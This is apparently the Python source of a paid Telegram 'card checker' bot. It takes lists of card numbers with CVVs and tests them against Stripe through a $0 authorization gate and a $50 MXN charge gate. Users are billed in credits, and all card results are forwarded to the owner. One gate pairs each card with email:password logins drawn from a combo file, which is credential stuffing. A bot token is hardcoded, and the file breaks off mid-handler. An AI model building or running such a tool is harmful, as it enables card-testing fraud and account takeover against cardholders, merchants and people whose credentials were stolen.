#!/usr/bin/env python3
from datetime import datetime
import os
import queue
import random
import re
import sys
import threading
import time
from telebot import apihelper, TeleBot
from telebot.types import InlineKeyboardButton, InlineKeyboardMarkup

import gate_krispy
import gate_stripe_charged

# Activar reintentos automáticos en fallas de red de Telegram
apihelper.RETRY_ON_ERROR = True

# Detectar ruta (Railway o Local)
if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

# =========================================================
# CONFIGURACIÓN DESDE VARIABLES DE ENTORNO (RAILWAY)
# =========================================================
TOKEN = os.getenv("TOKEN", "8531578967:AAEZykF8G26VsWB2C27h-ign6P3X7-Xrx0s")
PROPIETARIO_ID_ENV = os.getenv("PROPIETARIO_ID", "5504611412")
try:
    PROPIETARIO_ID = int(PROPIETARIO_ID_ENV)
except ValueError:
    PROPIETARIO_ID = 5504611412

GRUPO_INVITE_URL = "https://t.me/+kIN_CgyaWP5lZDUx"
GRUPO_ID_ENV = os.getenv("GRUPO_ID", "").strip()
try:
    GRUPO_ID = int(GRUPO_ID_ENV) if GRUPO_ID_ENV else None
except ValueError:
    GRUPO_ID = None

bot = TeleBot(TOKEN)

# Estado y colas aisladas por usuario
estado_lock = threading.Lock()
estados_usuarios = {}
colas_usuarios = {}
hilos_usuarios = {}
gate_pendiente_usuario = {}
usuarios_espera_alerta = set()
espera_lock = threading.Lock()

# Contadores globales
contador_fail = 0
contador_success = 0
contador_expiradas = 0

# =========================================================
# RUTAS PERSISTENTES (VOLUMEN DE RAILWAY)
# =========================================================
DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

ARCHIVO_CLIENTES = os.path.join(DATA_DIR, "clientes.txt")

creditos_lock = threading.Lock()

CREDITOS_INICIALES = 40.0  # 🎁 Créditos gratis para nuevos usuarios


def crear_estado_vacio(usuario="Anónimo", chat_id=None, user_id=None, gate_name="krispy", expiradas=0):
    return {
        "en_progreso": False,
        "detener": False,
        "total": 0,
        "procesados": 0,
        "exitosos": 0,
        "fallidos": 0,
        "expiradas": expiradas,
        "lista_exitos": [],
        "lista_fallos": [],
        "usuario_actual": usuario,
        "chat_id_actual": chat_id,
        "user_id_actual": user_id,
        "gate_actual": gate_name
    }


def obtener_estado_usuario(user_id):
    uid_key = int(user_id)
    with estado_lock:
        if uid_key not in estados_usuarios:
            estados_usuarios[uid_key] = crear_estado_vacio(user_id=uid_key)
        return estados_usuarios[uid_key]


def obtener_cola_usuario(user_id):
    uid_key = int(user_id)
    with estado_lock:
        if uid_key not in colas_usuarios:
            colas_usuarios[uid_key] = queue.Queue()
        return colas_usuarios[uid_key]


def limpiar_cola_usuario(user_id):
    cola = obtener_cola_usuario(user_id)
    while not cola.empty():
        try:
            cola.get_nowait()
            cola.task_done()
        except queue.Empty:
            break


def formatear_saldo(valor):
    """Formatea el saldo mostrando decimales solo si existen (ej. 39.5 o 40)."""
    if valor is None:
        return "0"
    val_float = round(float(valor), 2)
    return int(val_float) if val_float.is_integer() else val_float


def obtener_costos_gate(gate_name):
    if gate_name == "stripe_charged":
        return gate_stripe_charged.COSTO_SUCCESS, gate_stripe_charged.COSTO_FAIL
    return gate_krispy.COSTO_SUCCESS, gate_krispy.COSTO_FAIL


def notificar_propietario(mensaje):
    """Envía un mensaje de log/reporte al propietario."""
    try:
        bot.send_message(PROPIETARIO_ID, mensaje, parse_mode="HTML")
    except Exception as e:
        print(f"Error al notificar al propietario: {e}")


def cargar_clientes():
    clientes = {}
    if not os.path.exists(ARCHIVO_CLIENTES):
        return clientes
    with open(ARCHIVO_CLIENTES, "r", encoding="utf-8") as f:
        for linea in f:
            linea = linea.strip()
            if not linea or linea.startswith("#"):
                continue
            partes = [p.strip() for p in linea.split(",")]
            if len(partes) >= 3:
                uid, uname, creds = partes[:3]
                try:
                    clientes[uid] = {"username": uname, "creditos": round(float(creds), 2)}
                except ValueError:
                    pass
    return clientes


def guardar_clientes(clientes):
    with open(ARCHIVO_CLIENTES, "w", encoding="utf-8") as f:
        for uid, data in clientes.items():
            saldo_guardar = formatear_saldo(data["creditos"])
            f.write(f"{uid},{data['username']},{saldo_guardar}\n")


def obtener_saldo(user_id):
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            return clientes[user_str]["creditos"]
        return None


def usuario_en_grupo(user_id):
    """Verifica si user_id es miembro activo del grupo."""
    if GRUPO_ID is None:
        return False
    try:
        member = bot.get_chat_member(GRUPO_ID, user_id)
        return getattr(member, "status", None) in ("creator", "administrator", "member", "restricted")
    except Exception as e:
        print(f"Error verificando membresía en grupo: {e}")
        return False


def enviar_requisito_grupo(chat_id, first_name):
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("📢 Entrar al Grupo", url=GRUPO_INVITE_URL))
    markup.add(InlineKeyboardButton("✅ Ya entré, reclamar créditos", callback_data="btn_verificar_grupo"))
    texto = (
        f"👋 ¡Hola {first_name}!\n\n"
        f"🎁 Para recibir tus <b>{formatear_saldo(CREDITOS_INICIALES)} créditos gratis</b> de nuevo registro, "
        f"primero debes unirte a nuestro grupo:\n"
        f"👉 {GRUPO_INVITE_URL}\n\n"
        f"Una vez dentro, presiona <b>«✅ Ya entré, reclamar créditos»</b>."
    )
    bot.send_message(chat_id, texto, parse_mode="HTML", reply_markup=markup)


def registrar_usuario(user_id, username):
    """Registra al usuario y le otorga créditos gratis si es su primera vez."""
    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        clean_uname = (username or "anonimo").lstrip("@")
        
        if user_str in clientes:
            if clientes[user_str]["username"] != clean_uname:
                clientes[user_str]["username"] = clean_uname
                guardar_clientes(clientes)
            return False, clientes[user_str]["creditos"]
        
        clientes[user_str] = {"username": clean_uname, "creditos": CREDITOS_INICIALES}
        guardar_clientes(clientes)

        notificar_propietario(
            f"👤 <b>NUEVO REGISTRO EN EL BOT (+{formatear_saldo(CREDITOS_INICIALES)} CRÉDITOS)</b>\n"
            f"• <b>Usuario:</b> @{clean_uname}\n"
            f"• <b>ID:</b> <code>{user_id}</code>\n"
            f"• <b>Bono otorgado:</b> {formatear_saldo(CREDITOS_INICIALES)} créditos gratis"
        )
        return True, CREDITOS_INICIALES


def modificar_creditos_por_identificador(identificador, cantidad):
    """Permite sumar o restar créditos buscando por ID o Username."""
    with creditos_lock:
        clientes = cargar_clientes()
        id_buscado = str(identificador).strip().lstrip("@")
        
        user_key = None
        if id_buscado in clientes:
            user_key = id_buscado
        else:
            for uid, data in clientes.items():
                if data["username"].lower() == id_buscado.lower():
                    user_key = uid
                    break
        
        if not user_key:
            return False, "Usuario no encontrado en la base de datos."
        
        clientes[user_key]["creditos"] = round(clientes[user_key]["creditos"] + cantidad, 2)
        if clientes[user_key]["creditos"] < 0:
            clientes[user_key]["creditos"] = 0.0
            
        nuevo_saldo = clientes[user_key]["creditos"]
        guardar_clientes(clientes)
        return True, (user_key, clientes[user_key]["username"], nuevo_saldo)


def cobrar_creditos_por_resultado(user_id, es_exito, gate_name="krispy"):
    costo_success, costo_fail = obtener_costos_gate(gate_name)
    costo = costo_success if es_exito else costo_fail
    if costo == 0:
        return obtener_saldo(user_id) or 0, 0

    with creditos_lock:
        clientes = cargar_clientes()
        user_str = str(user_id)
        if user_str in clientes:
            clientes[user_str]["creditos"] = round(
                max(0.0, clientes[user_str]["creditos"] - costo), 2
            )
            nuevo_saldo = clientes[user_str]["creditos"]
            guardar_clientes(clientes)
            return nuevo_saldo, costo
        return 0, costo


def validar_tarjeta(cc, mes, anio, cvv):
    if not (cc.isdigit() and len(cc) in [15, 16]):
        return False, "FORMATO_INVALIDO_CC"
    if not (mes.isdigit() and 1 <= int(mes) <= 12):
        return False, "FORMATO_INVALIDO_MES"
    if len(anio) == 2:
        anio_4 = f"20{anio}"
    elif len(anio) == 4:
        anio_4 = anio
    else:
        return False, "FORMATO_INVALIDO_ANIO"
    if not (cvv.isdigit() and len(cvv) in [3, 4]):
        return False, "FORMATO_INVALIDO_CVV"

    ahora = datetime.now()
    anio_int = int(anio_4)
    mes_int = int(mes)

    if anio_int < ahora.year or (anio_int == ahora.year and mes_int < ahora.month):
        return False, "EXPIRADA"

    return True, anio_4


def notificar_usuarios_en_espera():
    with espera_lock:
        if not usuarios_espera_alerta:
            return
        for u_id in list(usuarios_espera_alerta):
            try:
                bot.send_message(
                    u_id, 
                    "🔔 <b>¡El sistema ya está libre!</b> Ya puedes enviar tu nuevo lote de tarjetas.", 
                    parse_mode="HTML"
                )
            except Exception:
                pass
        usuarios_espera_alerta.clear()


def obtener_menu_principal():
    markup = InlineKeyboardMarkup()
    btn_check = InlineKeyboardButton("⚡ STRIPE AUTH (SIN CARGO)", callback_data="btn_check_ccs")
    btn_charged = InlineKeyboardButton("⚡ STRIPE CHARGED ($50 MXN)", callback_data="btn_stripe_charged")
    btn_saldo = InlineKeyboardButton("💰 Mis Créditos", callback_data="btn_saldo")
    btn_instrucciones = InlineKeyboardButton("📖 Instrucciones", callback_data="btn_instrucciones")
    btn_formato = InlineKeyboardButton("📌 Formato Correcto", url="https://t.me/filtro_carbon_bot")
    btn_comprar = InlineKeyboardButton("🛒 Comprar", url="https://t.me/Juanper33z")
    btn_grupo = InlineKeyboardButton("📢 Mi Grupo", url=GRUPO_INVITE_URL)

    markup.row(btn_check, btn_charged)
    markup.row(btn_saldo, btn_instrucciones)
    markup.row(btn_formato, btn_comprar)
    markup.row(btn_grupo)
    return markup


def generar_resumen_proceso(user_id=None):
    est = obtener_estado_usuario(user_id) if user_id else crear_estado_vacio()
    saldo_actual = formatear_saldo(obtener_saldo(user_id)) if user_id else "N/A"
    if est.get("gate_actual") == "stripe_charged":
        resumen = (
            "📊 <b>RESUMEN DEL PROCESO — STRIPE CHARGED</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Total procesadas:</b> <code>{est['procesados']}/{est['total']}</code>\n"
            f"✅ <b>SUCCESS ($50 MXN):</b> <code>{est['exitosos']}</code>\n"
            f"❌ <b>FAIL:</b> <code>{est['fallidos']}</code>\n"
            f"⏳ <b>EXPIRADAS:</b> <code>{est['expiradas']}</code>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💰 <b>Saldo disponible:</b> <code>{saldo_actual}</code> créditos\n"
            f"👑 <b>Creador:</b> @juanper33z\n"
        )
    else:
        resumen = (
            "📊 <b>RESUMEN DEL PROCESO — STRIPE AUTH (SIN CARGO)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Total procesadas:</b> <code>{est['procesados']}/{est['total']}</code>\n"
            f"✅ <b>SUCCESS (AUTH):</b> <code>{est['exitosos']}</code>\n"
            f"❌ <b>FAIL:</b> <code>{est['fallidos']}</code>\n"
            f"⏳ <b>EXPIRADAS:</b> <code>{est['expiradas']}</code>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💰 <b>Saldo disponible:</b> <code>{saldo_actual}</code> créditos\n"
            f"👑 <b>Propietario:</b> @juanper33z\n"
        )
    return resumen


def generar_informe_propietario(user_id=None):
    est = obtener_estado_usuario(user_id) if user_id else crear_estado_vacio()
    uid_act = est["user_id_actual"]
    saldo_usuario = formatear_saldo(obtener_saldo(uid_act)) if uid_act else "N/A"
    
    informe = f"🏁 <b>REPORTES Y RESULTADOS DE LOTE</b>\n"
    informe += f"👤 <b>Usuario:</b> @{est['usuario_actual']} (<code>{uid_act}</code>)\n"
    informe += f"💰 <b>Saldo restante:</b> {saldo_usuario} cr.\n"
    informe += f"📊 <b>Totales:</b> {est['procesados']}/{est['total']} (✅ {est['exitosos']} | ❌ {est['fallidos']})\n\n"

    informe += "🟢 <b>ÉXITOS (LIVES):</b>\n"
    if est["lista_exitos"]:
        for item in est["lista_exitos"]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
    else:
        informe += "<i>Ninguna tarjeta aprobada.</i>\n"

    informe += "\n🔴 <b>FALLOS (FAILS):</b>\n"
    if est["lista_fallos"]:
        for item in est["lista_fallos"][:25]:
            informe += f"• <code>{item['cc']}</code> | {item['msg']}\n"
        if len(est["lista_fallos"]) > 25:
            informe += f"<i>...y {len(est['lista_fallos']) - 25} fallos más.</i>\n"
    else:
        informe += "<i>Sin fallos registrados.</i>\n"

    return informe


def solicitar_datos_ccs(chat_id, user_id, gate_name="krispy"):
    saldo = obtener_saldo(user_id)
    if saldo is None:
        bot.send_message(chat_id, "❌ No estás registrado. Escribe /start primero.")
        return

    costo_success, costo_fail = obtener_costos_gate(gate_name)
    minimo_necesario = max(costo_success, costo_fail)
    if saldo < minimo_necesario:
        if gate_name == "stripe_charged":
            bot.send_message(
                chat_id,
                f"⛔ <b>Saldo insuficiente para iniciar</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 <b>Tu saldo actual:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
                f"⚠️ <b>Mínimo requerido:</b> <code>{formatear_saldo(minimo_necesario)}</code> créditos\n\n"
                f"💬 Contacta a @juanper33z para recargar tus créditos.",
                parse_mode="HTML",
            )
        else:
            bot.send_message(
                chat_id,
                f"⛔ <b>Saldo insuficiente para iniciar</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"💳 <b>Tu saldo actual:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
                f"⚠️ <b>Mínimo requerido:</b> <code>{formatear_saldo(minimo_necesario)}</code> créditos\n\n"
                f"💬 Contacta a @juanper33z para recargar tus créditos.",
                parse_mode="HTML",
            )
        return

    est = obtener_estado_usuario(user_id)
    with estado_lock:
        if est["en_progreso"]:
            markup_aviso = InlineKeyboardMarkup()
            markup_aviso.add(InlineKeyboardButton("🔔 Avisarme cuando esté libre", callback_data="btn_avisar"))
            bot.send_message(
                chat_id,
                "⚠️ Ya tienes un proceso de verificación en ejecución. Usa /stop para detenerlo y restablecerlo o pide que te avise.",
                reply_markup=markup_aviso,
            )
            return

    with estado_lock:
        gate_pendiente_usuario[int(user_id)] = gate_name

    if gate_name == "stripe_charged":
        bot.send_message(
            chat_id,
            f"⚡ <b>GATE: STRIPE CHARGED ($50 MXN)</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>Saldo disponible:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
            f"✅ <b>Costo por SUCCESS:</b> <code>{formatear_saldo(costo_success)}</code> créditos\n"
            f"❌ <b>Costo por FAIL:</b> <code>{costo_fail}</code> créditos\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            "📥 Envía tus tarjetas en formato <code>CC|MM|AAAA|CVV</code> o sube un archivo <code>.txt</code>:\n"
            "<i>(Si tu lista está desordenada, puedes limpiarla con @filtro_carbon_bot)</i>",
            parse_mode="HTML",
        )
    else:
        bot.send_message(
            chat_id,
            f"⚡ <b>GATE: STRIPE AUTH (SIN CARGO)</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>Saldo disponible:</b> <code>{formatear_saldo(saldo)}</code> créditos\n"
            f"💵 <b>Monto de prueba:</b> <code>$0 MXN (SIN CARGO)</code>\n"
            f"✅ <b>Costo por SUCCESS:</b> <code>{formatear_saldo(costo_success)}</code> créditos\n"
            f"❌ <b>Costo por FAIL:</b> <code>{formatear_saldo(costo_fail)}</code> créditos (GRATIS)\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            "📥 Envía tus tarjetas en formato <code>CC|MM|AAAA|CVV</code> o sube un archivo <code>.txt</code>:\n"
            "<i>(Si tu lista está desordenada, puedes limpiarla con @filtro_carbon_bot)</i>",
            parse_mode="HTML",
        )


def worker_usuario(user_id):
    est = obtener_estado_usuario(user_id)
    cola = obtener_cola_usuario(user_id)
    ultima_gate = "krispy"

    while True:
        with estado_lock:
            detener_flag = est["detener"]
            en_prog = est["en_progreso"]
        if detener_flag or not en_prog:
            break

        try:
            tarea = cola.get(timeout=0.5)
        except queue.Empty:
            with estado_lock:
                if est["procesados"] >= est["total"] or est["detener"]:
                    est["en_progreso"] = False
                    break
            continue

        try:
            chat_id = tarea.get("chat_id")
            linea_cc = tarea.get("linea_cc")
            gate_name = tarea.get("gate", "krispy")
            ultima_gate = gate_name

            with estado_lock:
                if est["detener"]:
                    break

            if user_id:
                saldo_actual = obtener_saldo(user_id)
                costo_success, costo_fail = obtener_costos_gate(gate_name)
                minimo_req = max(costo_success, costo_fail)
                if saldo_actual is None or saldo_actual < minimo_req:
                    with estado_lock:
                        est["en_progreso"] = False
                        est["detener"] = True
                    limpiar_cola_usuario(user_id)
                    bot.send_message(
                        chat_id, 
                        f"⛔ <b>Proceso detenido:</b> Tu saldo actual es de <b>{formatear_saldo(saldo_actual)} créditos</b> y necesitas al menos <b>{formatear_saldo(minimo_req)} créditos</b> para continuar procesando.", 
                        parse_mode="HTML"
                    )
                    break

            if gate_name == "stripe_charged":
                exito, mensaje_resultado = gate_stripe_charged.procesar_tarjeta_api(linea_cc)
            else:
                correo = tarea.get("correo")
                password = tarea.get("password")
                exito, mensaje_resultado = gate_krispy.procesar_tarjeta_api(correo, password, linea_cc)

            if user_id:
                cobrar_creditos_por_resultado(user_id, exito, gate_name)

            with estado_lock:
                est["procesados"] += 1
                if exito:
                    est["exitosos"] += 1
                    est["lista_exitos"].append({"cc": linea_cc, "msg": mensaje_resultado})
                else:
                    est["fallidos"] += 1
                    est["lista_fallos"].append({"cc": linea_cc, "msg": mensaje_resultado})

            # Notificación en tiempo real para el cliente (tanto Success como Fail)
            notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_resultado, gate_name)

            with estado_lock:
                if est["procesados"] >= est["total"] or est["detener"]:
                    est["en_progreso"] = False
                    if est["procesados"] >= est["total"] and not est["detener"]:
                        resumen_final = generar_resumen_proceso(user_id)
                        bot.send_message(
                            chat_id, 
                            "🏁 <b>¡Proceso completado con éxito!</b>\n\n" + resumen_final, 
                            parse_mode="HTML"
                        )
                        notificar_propietario(generar_informe_propietario(user_id))
                        notificar_usuarios_en_espera()
                    break

        except Exception as e:
            print(f"Error en worker HTTP usuario {user_id}: {e}")
        finally:
            cola.task_done()

        with estado_lock:
            if est["detener"] or not est["en_progreso"]:
                break

        if ultima_gate == "stripe_charged":
            time.sleep(10)
        else:
            time.sleep(1)

    with estado_lock:
        est["en_progreso"] = False
        if hilos_usuarios.get(user_id) is threading.current_thread():
            hilos_usuarios.pop(user_id, None)


def notificar_resultado_telegram(chat_id, exito, linea_cc, mensaje_detectado, gate_name="krispy"):
    if not chat_id:
        return
    if gate_name == "stripe_charged":
        costo_success, costo_fail = obtener_costos_gate("stripe_charged")
        if exito:
            mensaje = (
                f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>SUCCESS✅</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"💵 <b>Cargo:</b> Se realizó un cargo exitoso de <b>$50 MXN</b> ✅\n"
                f"💎 <b>Costo:</b> -{formatear_saldo(costo_success)} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Creador:</b> @juanper33z"
            )
        else:
            mensaje = (
                f"⚡ <b>GATE: STRIPE CHARGED</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>FAIL❌</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"🚫 <b>Estado de cargo:</b> El cargo de <b>$50 MXN</b> no se pudo procesar ❌\n"
                f"💎 <b>Costo:</b> -{costo_fail} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Propietario:</b> @juanper33z"
            )
    else:
        costo_success, costo_fail = obtener_costos_gate("krispy")
        if exito:
            mensaje = (
                f"⚡ <b>GATE: STRIPE AUTH (SIN CARGO)</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>SUCCESS✅</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"🛡️ <b>Estado de cargo:</b> Verificación AUTH sin cargo ($0 MXN) ✅\n"
                f"💎 <b>Costo:</b> -{formatear_saldo(costo_success)} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Propietario:</b> @juanper33z"
            )
        else:
            mensaje = (
                f"⚡ <b>GATE: STRIPE AUTH (SIN CARGO)</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"STATUS: <b>FAIL❌</b>\n"
                f"💳 <code>{linea_cc}</code>\n"
                f"💬 <b>Mensaje:</b> <i>{mensaje_detectado[:100]}</i>\n"
                f"🛡️ <b>Estado de cargo:</b> Sin cargo realizado ($0 MXN) — Tarjeta rechazada ❌\n"
                f"💎 <b>Costo:</b> -{formatear_saldo(costo_fail)} créditos\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>Propietario:</b> @juanper33z"
            )
    try:
        bot.send_message(chat_id, mensaje, parse_mode="HTML")
    except Exception:
        pass


def recibir_datos_lote(message, gate_name="krispy"):
    chat_id = message.chat.id
    user_id = message.from_user.id
    username = message.from_user.username or "Anonimo"
    texto_entrada = ""

    if message.document:
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            texto_entrada = downloaded_file.decode("utf-8", errors="ignore")
        except Exception as e:
            bot.send_message(chat_id, f"❌ Error al leer el archivo: {e}")
            return
    elif message.text:
        texto_entrada = message.text

    if not texto_entrada.strip():
        bot.send_message(chat_id, "⚠️ No se recibió texto válido.")
        return

    patron = re.compile(r'(\d{15,16})[|/]?\s*(\d{2})[|/]\s*(\d{2,4})[|/]\s*(\d{3,4})')

    tarjetas_validas = []
    tarjetas_rechazadas = []

    for linea in texto_entrada.splitlines():
        linea = linea.strip()
        if not linea:
            continue
        coincidencia = patron.search(linea)
        if not coincidencia:
            tarjetas_rechazadas.append((linea, "FORMATO_MAL"))
            continue

        cc, mes, anio, cvv = coincidencia.groups()
        es_valida, resultado = validar_tarjeta(cc, mes, anio, cvv)

        if es_valida:
            linea_limpia = f"{cc}|{mes}|{resultado}|{cvv}"
            tarjetas_validas.append(linea_limpia)
        else:
            tarjetas_rechazadas.append((linea, resultado))

    if tarjetas_rechazadas:
        reporte_descartes = "⚠️ <b>Tarjetas omitidas (Sin cobro de créditos):</b>\n\n"
        for item, motivo in tarjetas_rechazadas[:20]:
            reporte_descartes += f"❌ <code>{item}</code> ➔ <b>{motivo}</b>\n"
        bot.send_message(chat_id, reporte_descartes, parse_mode="HTML")

    if not tarjetas_validas:
        bot.send_message(
            chat_id, 
            "⛔ Ninguna tarjeta válida para procesar.\n\n"
            "💡 Si tienes un texto sin formato, usa @filtro_carbon_bot para ordenarlos.",
            parse_mode="HTML"
        )
        return

    combos = []
    if gate_name != "stripe_charged":
        combos_path = os.path.join(BASE_DIR, "COMBO.txt")
        if not os.path.exists(combos_path):
            bot.send_message(chat_id, "❌ No se encontró el archivo `combo.txt` en el servidor.")
            return
        
        with open(combos_path, "r", encoding="utf-8") as f:
            combos = [l.strip() for l in f if ":" in l and l.strip()]

        if not combos:
            bot.send_message(chat_id, "❌ El archivo `combo.txt` está vacío.")
            return

    limpiar_cola_usuario(user_id)
    cola = obtener_cola_usuario(user_id)
    exp_lote = len([r for r in tarjetas_rechazadas if r[1] == "EXPIRADA"])

    with estado_lock:
        estados_usuarios[int(user_id)] = {
            "en_progreso": True,
            "detener": False,
            "total": len(tarjetas_validas),
            "procesados": 0,
            "exitosos": 0,
            "fallidos": 0,
            "expiradas": exp_lote,
            "lista_exitos": [],
            "lista_fallos": [],
            "usuario_actual": username,
            "chat_id_actual": chat_id,
            "user_id_actual": user_id,
            "gate_actual": gate_name
        }
        gate_pendiente_usuario.pop(int(user_id), None)

    global contador_expiradas
    contador_expiradas += exp_lote

    for linea_cc in tarjetas_validas:
        if gate_name == "stripe_charged":
            cola.put({
                "linea_cc": linea_cc,
                "chat_id": chat_id,
                "user_id": user_id,
                "gate": gate_name
            })
        else:
            linea_combo = random.choice(combos)
            try:
                correo, password = linea_combo.split(":", 1)
            except ValueError:
                continue

            cola.put({
                "linea_cc": linea_cc,
                "correo": correo.strip(),
                "password": password.strip(),
                "chat_id": chat_id,
                "user_id": user_id,
                "gate": gate_name
            })

    with estado_lock:
        hilo_previo = hilos_usuarios.get(user_id)
        if not hilo_previo or not hilo_previo.is_alive():
            nuevo_hilo = threading.Thread(
                target=worker_usuario,
                args=(user_id,),
                daemon=True,
                name=f"Worker-HTTP-{user_id}"
            )
            hilos_usuarios[user_id] = nuevo_hilo
            nuevo_hilo.start()

    if gate_name == "stripe_charged":
        bot.send_message(
            chat_id,
            f"🚀 <b>Lote aceptado en STRIPE CHARGED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Tarjetas en cola:</b> <code>{len(tarjetas_validas)}</code>\n"
            f"💵 <b>Monto de prueba:</b> <code>$50 MXN</code>\n"
            f"👑 <b>By:</b> @juanper33z",
            parse_mode="HTML"
        )
    else:
        bot.send_message(
            chat_id,
            f"🚀 <b>Lote aceptado en STRIPE AUTH (SIN CARGO)</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Tarjetas en cola:</b> <code>{len(tarjetas_validas)}</code>\n"
            f"💵 <b>Monto de prueba:</b> <code>$0 MXN (SIN CARGO)</code>\n"
            f"👑 <b>By:</b> @juanper33z",
            parse_mode="HTML"
        )

    notificar_propietario(
        f"🚀 <b>NUEVO CHEQUEO INICIADO</b>\n"
        f"• <b>Gate:</b> <code>{gate_name}</code>\n"
        f"• <b>Usuario:</b> @{username} (<code>{user_id}</code>)\n"
        f"• <b>Total de CCs:</b> {len(tarjetas_validas)}"
    )


@bot.message_handler(commands=["start"])
def cmd_start(message):
    uid = message.from_user.id
    uname = message.from_user.username
    with estado_lock:
        gate_pendiente_usuario.pop(int(uid), None)
    saldo_existente = obtener_saldo(uid)

    if saldo_existente is None and not usuario_en_grupo(uid):
        enviar_requisito_grupo(message.chat.id, message.from_user.first_name)
        return

    creado, saldo = registrar_usuario(uid, uname)

    msg = f"👋 ¡Hola {message.from_user.first_name}!\n\n"
    if creado:
        msg += f"🎉 <b>¡Bienvenido! Se te han otorgado {formatear_saldo(CREDITOS_INICIALES)} créditos gratis</b> por registrarte.\n\n"
    msg += f"💰 <b>Tus créditos actuales:</b> {formatear_saldo(saldo)}\n\nUsa el menú para navegar."
    bot.send_message(message.chat.id, msg, parse_mode="HTML", reply_markup=obtener_menu_principal())


@bot.message_handler(commands=["id", "me", "perfil"])
def cmd_mi_perfil(message):
    """Muestra al cliente su ID, su Username y sus créditos actuales."""
    uid = message.from_user.id
    uname = message.from_user.username or "Sin usuario"
    saldo_existente = obtener_saldo(uid)
    if saldo_existente is None and not usuario_en_grupo(uid):
        enviar_requisito_grupo(message.chat.id, message.from_user.first_name)
        return
    registrar_usuario(uid, message.from_user.username)
    saldo = obtener_saldo(uid)

    texto = (
        "👤 <b>TUS DATOS DE PERFIL</b>\n"
        "─────────────────────────\n"
        f"• <b>Nombre:</b> {message.from_user.first_name}\n"
        f"• <b>Username:</b> @{uname}\n"
        f"• <b>ID de Telegram:</b> <code>{uid}</code>\n"
        f"• <b>Créditos disponibles:</b> <b>{formatear_saldo(saldo)}</b> 💰"
    )
    bot.send_message(message.chat.id, texto, parse_mode="HTML")


@bot.message_handler(commands=["creditos", "credit"])
def cmd_gestion_creditos(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del administrador.")
        return

    partes = message.text.split()
    if len(partes) < 3:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso incorrecto del comando.</b>\n\n"
            "Formatos válidos:\n"
            "• <code>/creditos ID_o_Username +20</code> (para sumar)\n"
            "• <code>/creditos ID_o_Username -10</code> (para restar)\n"
            "• <code>/creditos ID_o_Username 50</code> (establece/suma directa)",
            parse_mode="HTML"
        )
        return

    identificador = partes[1]
    param_cant = partes[2]

    try:
        if param_cant.startswith("+"):
            cantidad = float(param_cant[1:])
        elif param_cant.startswith("-"):
            cantidad = -float(param_cant[1:])
        else:
            cantidad = float(param_cant)
    except ValueError:
        bot.send_message(message.chat.id, "❌ Cantidad inválida. Debe ser un número (ej: <code>+20</code> o <code>-10</code>).", parse_mode="HTML")
        return

    exito, resultado = modificar_creditos_por_identificador(identificador, cantidad)
    if not exito:
        bot.send_message(message.chat.id, f"❌ {resultado}", parse_mode="HTML")
        return

    uid_afectado, uname_afectado, nuevo_saldo = resultado
    cant_fmt = formatear_saldo(cantidad)
    signo_str = f"+{cant_fmt}" if cantidad >= 0 else str(cant_fmt)

    bot.send_message(
        message.chat.id,
        f"✅ <b>CRÉDITOS ACTUALIZADOS CON ÉXITO</b>\n\n"
        f"• <b>Usuario:</b> @{uname_afectado}\n"
        f"• <b>ID:</b> <code>{uid_afectado}</code>\n"
        f"• <b>Modificación:</b> <code>{signo_str}</code> créditos\n"
        f"• <b>Nuevo saldo total:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
        parse_mode="HTML"
    )

    try:
        bot.send_message(
            int(uid_afectado),
            f"🔔 <b>¡El administrador ha actualizado tus créditos!</b>\n\n"
